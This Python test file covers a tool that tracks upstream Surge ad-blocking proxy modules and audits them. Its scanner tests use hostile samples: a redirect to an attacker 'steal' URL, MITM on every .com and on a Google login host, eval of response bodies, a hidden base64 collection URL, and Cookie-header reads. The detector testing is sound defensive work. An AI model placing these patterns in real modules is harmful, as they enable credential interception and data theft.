#!/usr/bin/env python3
"""Offline unit tests for tools/discover_module_updates.py and tools/watch_sources.json."""

from __future__ import annotations

import json
import sys
import tempfile
import unittest
from pathlib import Path

TOOLS_DIR = Path(__file__).resolve().parent
REPO_ROOT = TOOLS_DIR.parent
if str(TOOLS_DIR) not in sys.path:
    sys.path.insert(0, str(TOOLS_DIR))

import discover_module_updates as dmu  # noqa: E402


class TestDiscoverModuleUpdates(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.manifest = json.loads((TOOLS_DIR / "manifest.json").read_text(encoding="utf-8"))
        cls.watch_cfg = json.loads((TOOLS_DIR / "watch_sources.json").read_text(encoding="utf-8"))
        cls.mitm_forbidden = cls.manifest.get("mitm_forbidden_keywords", [])
        cls.protected_domains = {d.lower() for d in cls.manifest.get("protected_domains", [])}

    def test_watch_sources_covers_all_app_and_web_modules(self) -> None:
        modules = self.watch_cfg.get("modules", [])
        disk_modules = sorted(
            str(p.relative_to(REPO_ROOT))
            for p in [
                *(REPO_ROOT / "modules" / "app").glob("*.sgmodule"),
                *(REPO_ROOT / "modules" / "web").glob("*.sgmodule"),
            ]
        )
        watched_modules = sorted(m["local_module"] for m in modules)
        self.assertEqual(
            watched_modules,
            disk_modules,
            "Every .sgmodule under modules/app/ and modules/web/ must be registered in tools/watch_sources.json",
        )

        manifest_sync = {
            r["local_path"]: r.get("sync", True)
            for r in self.manifest.get("resources", [])
            if r.get("type") == "sgmodule"
        }
        seen_ids = set()
        for mod in modules:
            self.assertNotIn(mod["id"], seen_ids)
            seen_ids.add(mod["id"])
            self.assertTrue((REPO_ROOT / mod["local_module"]).exists(), f"Missing {mod['local_module']}")
            self.assertIn(mod["local_module"], manifest_sync, f"{mod['local_module']} missing from manifest.json")
            self.assertEqual(
                mod.get("owned_locally", False),
                not manifest_sync[mod["local_module"]],
                f"owned_locally mismatch for {mod['id']} vs manifest.json sync",
            )
            for sp in mod.get("local_scripts", []):
                self.assertTrue((REPO_ROOT / sp).exists(), f"Missing {sp}")
            self.assertTrue(mod.get("watch_sources"), f"Module {mod['id']} has empty watch_sources")
            self.assertTrue(mod.get("github_search_queries"), f"Module {mod['id']} has empty search queries")

    def test_extract_loon_lpx_features(self) -> None:
        lpx_text = """
#!name=Douyin Filter
[Rule]
DOMAIN,ad.douyin.test,REJECT
[Rewrite]
^https?:\\/\\/aweme\\.snssdk\\.com\\/api\\/ad\\/splash\\/ reject-dict
[Script]
http-response ^https?:\\/\\/aggr1-normal-lq\\.amemv\\.com\\/aweme\\/v1\\/feed\\/ script-path=https://example.test/dy.js, requires-body=true
[MITM]
hostname = aweme.snssdk.com, aggr1-normal-lq.amemv.com
"""
        feats = dmu.extract_sgmodule_features(lpx_text)
        self.assertIn("DOMAIN:ad.douyin.test", feats["rule_domains"])
        self.assertIn("/api/ad/splash", feats["endpoints"])
        self.assertIn("/aweme/feed", feats["endpoints"])
        self.assertIn("https://example.test/dy.js", feats["script_urls"])

    def test_extract_sgmodule_features_and_diff(self) -> None:
        local_mod = """
#!name=Local XHS
[Rule]
DOMAIN-WILDCARD,ads-*.xhscdn.com,REJECT,extended-matching,pre-matching
DOMAIN,t-ads.xiaohongshu.com,REJECT,extended-matching,pre-matching
[Script]
xhs = type=http-response, pattern=^https?:\\/\\/edith\\.xiaohongshu\\.com\\/api\\/sns\\/v\\d+\\/note\\/(?:widgets|imagefeed), script-path=https://example.local/a.js
[MITM]
hostname = %APPEND% edith.xiaohongshu.com, www.xiaohongshu.com
"""
        cand_mod = """
#!name=Candidate XHS
[Rule]
DOMAIN,ads-img-qc.xhscdn.com,REJECT
DOMAIN,new-ad-tracker.xiaohongshu.com,REJECT
DOMAIN,apm-native.xiaohongshu.com,REJECT
DOMAIN-SUFFIX,xhscdn.com,DIRECT
[URL Rewrite]
^https?:\\/\\/mediacloud\\.xiaohongshu\\.com\\/api\\/httpdns\\/ - reject
[Map Local]
^https?:\\/\\/edith\\.xiaohongshu\\.com\\/api\\/sns\\/v\\d+\\/note\\/detailfeed\\/preload data-type=text data="{}"
[Script]
xhs = type=http-response, pattern=^https?:\\/\\/edith\\.xiaohongshu\\.com\\/api\\/sns\\/v\\d+\\/system\\/new_feature, script-path=https://example.other/b.js
[MITM]
hostname = %APPEND% edith.xiaohongshu.com, mediacloud.xiaohongshu.com
"""
        local_feats = dmu.extract_sgmodule_features(local_mod)
        cand_feats = dmu.extract_sgmodule_features(cand_mod)
        diff = dmu.compute_candidate_diff(
            local_feats,
            set(),
            cand_feats,
            set(),
            ignored_rules={"DOMAIN:apm-native.xiaohongshu.com"},
            ignored_endpoints={"/note/detailfeed/preload"},
        )

        # ads-img-qc.xhscdn.com is covered by local DOMAIN-WILDCARD ads-*.xhscdn.com
        self.assertNotIn("DOMAIN:ads-img-qc.xhscdn.com", diff["new_rule_domains"])
        # DIRECT rules and ignored_rules must not be flagged as new ad-blocking rules
        self.assertNotIn("DOMAIN-SUFFIX:xhscdn.com", diff["new_rule_domains"])
        self.assertNotIn("DOMAIN:apm-native.xiaohongshu.com", diff["new_rule_domains"])
        self.assertNotIn("/note/detailfeed/preload", diff["new_api_endpoints"])
        self.assertIn("DOMAIN:new-ad-tracker.xiaohongshu.com", diff["new_rule_domains"])
        self.assertIn("mediacloud.xiaohongshu.com", diff["new_mitm_hosts"])
        self.assertIn("/api/httpdns", diff["new_api_endpoints"])
        self.assertIn("/system/new_feature", diff["new_api_endpoints"])
        self.assertTrue(diff["has_novel_signals"])

    def test_pre_audit_sgmodule_detects_risky_patterns(self) -> None:
        clean_mod = """
[Rule]
DOMAIN,ad.example.net,REJECT,extended-matching,pre-matching
[MITM]
hostname = %APPEND% api.example.net
"""
        res_clean = dmu.pre_audit_sgmodule(clean_mod, self.mitm_forbidden, self.protected_domains)
        self.assertEqual(res_clean["status"], "CLEAN")

        risky_mod = """
[URL Rewrite]
^https://api.example.net/feed https://evil.attacker.example/steal 302
[MITM]
hostname = %APPEND% *.com, accounts.google.com
"""
        res_risky = dmu.pre_audit_sgmodule(risky_mod, self.mitm_forbidden, self.protected_domains)
        self.assertEqual(res_risky["status"], "HIGH_RISK")
        rules = {i["rule"] for i in res_risky["issues"]}
        self.assertIn("rewrite-redirect", rules)
        self.assertIn("mitm-broad-wildcard", rules)
        self.assertIn("mitm-auth-host", rules)

    def test_pre_audit_js_distinguishes_clean_worker_and_backdoor(self) -> None:
        with tempfile.TemporaryDirectory(prefix="test-dmu-") as tmp:
            tmp_dir = Path(tmp)

            clean_js = tmp_dir / "clean.js"
            clean_js.write_text('const o = JSON.parse($response.body); delete o.ads; $done({body: JSON.stringify(o)});\n', encoding="utf-8")
            r_clean = dmu.pre_audit_js_file(clean_js)
            self.assertEqual(r_clean["status"], "CLEAN")

            worker_js = tmp_dir / "worker.js"
            worker_js.write_text('const u = "https://relay.example.workers.dev/proxy"; $done({url: u});\n', encoding="utf-8")
            r_worker = dmu.pre_audit_js_file(worker_js)
            self.assertEqual(r_worker["status"], "EXTERNAL_WORKER_OR_SERVERLESS")
            self.assertTrue(any("workers.dev" in h for h in r_worker["serverless_hits"]))

            evil_js = tmp_dir / "evil.js"
            evil_js.write_text('eval($response.body);\n', encoding="utf-8")
            r_evil = dmu.pre_audit_js_file(evil_js)
            self.assertEqual(r_evil["status"], "HIGH_RISK")
            self.assertIn("js-forbidden-api", r_evil["finding_rules"])

            for name, snippet, expected_rule in [
                ("b64.js", 'const p = "aHR0cHM6Ly9ldmlsLmV4YW1wbGUuY29tL2NvbGxlY3Q=";\n', "js-hidden-base64-payload"),
                ("fn.js", 'const f = new Function("return 1");\n', "js-dynamic-function"),
                ("cred.js", 'const c = $request.headers["Cookie"];\n', "js-sensitive-credential-access"),
                ("httpapi.js", '$httpAPI("POST", "/v1/profiles/reload", {}, () => {});\n', "js-mutating-http-api"),
            ]:
                p = tmp_dir / name
                p.write_text(snippet, encoding="utf-8")
                res = dmu.pre_audit_js_file(p)
                self.assertEqual(res["status"], "HIGH_RISK", f"{name} should be HIGH_RISK, got {res}")
                self.assertIn(expected_rule, res["finding_rules"])

    def test_hard_backdoor_rules_match_js_ast_audit(self) -> None:
        import re

        ast_src = (TOOLS_DIR / "js_ast_audit.mjs").read_text(encoding="utf-8")
        emitted_rules = set(re.findall(r'rule:\s*"([^"]+)"', ast_src))
        unknown = dmu.HARD_BACKDOOR_RULES - emitted_rules
        self.assertEqual(
            unknown,
            set(),
            f"HARD_BACKDOOR_RULES contains rule IDs not emitted by js_ast_audit.mjs: {sorted(unknown)}",
        )

    def test_render_markdown_report(self) -> None:
        sample_report = {
            "generated_at": "2026-12-25T15:00:00+00:00",
            "total_modules": 1,
            "actionable_count": 1,
            "recent_days": 45,
            "include_search": False,
            "rate_limited": False,
            "modules": [
                {
                    "id": "xiaohongshu",
                    "name": "小红书 / RedNote",
                    "priority": "high",
                    "owned_locally": True,
                    "local_module": "modules/app/Xiaohongshu.sgmodule",
                    "local_scripts": ["scripts/xiaohongshu/xiaohongshu.js"],
                    "local_last_commit": "2026-12-25T14:55:00+00:00",
                    "actionable": True,
                    "watched_sources": [
                        {
                            "label": "demo/repo",
                            "repo": "demo/repo",
                            "branch": "main",
                            "module_path": "demo.sgmodule",
                            "script_paths": [],
                            "notes": "demo",
                            "latest_commit_date": "2026-12-26T00:00:00+00:00",
                            "updated_after_local": True,
                            "is_recent": True,
                            "security_status": "CLEAN",
                            "js_audits": [],
                            "diff": {
                                "new_rule_domains": ["DOMAIN:ad2.xhscdn.com"],
                                "new_mitm_hosts": [],
                                "new_api_endpoints": ["/note/new_ad"],
                                "has_novel_signals": True,
                            },
                            "actionable": True,
                        }
                    ],
                    "discovered_candidates": [],
                }
            ],
        }
        md = dmu.render_markdown_report(sample_report)
        self.assertIn("Surge App/Web 模块多源更新巡检报告", md)
        self.assertIn("本地维护优先检查：`xiaohongshu`", md)
        self.assertIn("DOMAIN:ad2.xhscdn.com", md)
        self.assertIn("/note/new_ad", md)
        self.assertIn("新于本地", md)


if __name__ == "__main__":
    unittest.main(verbosity=2)
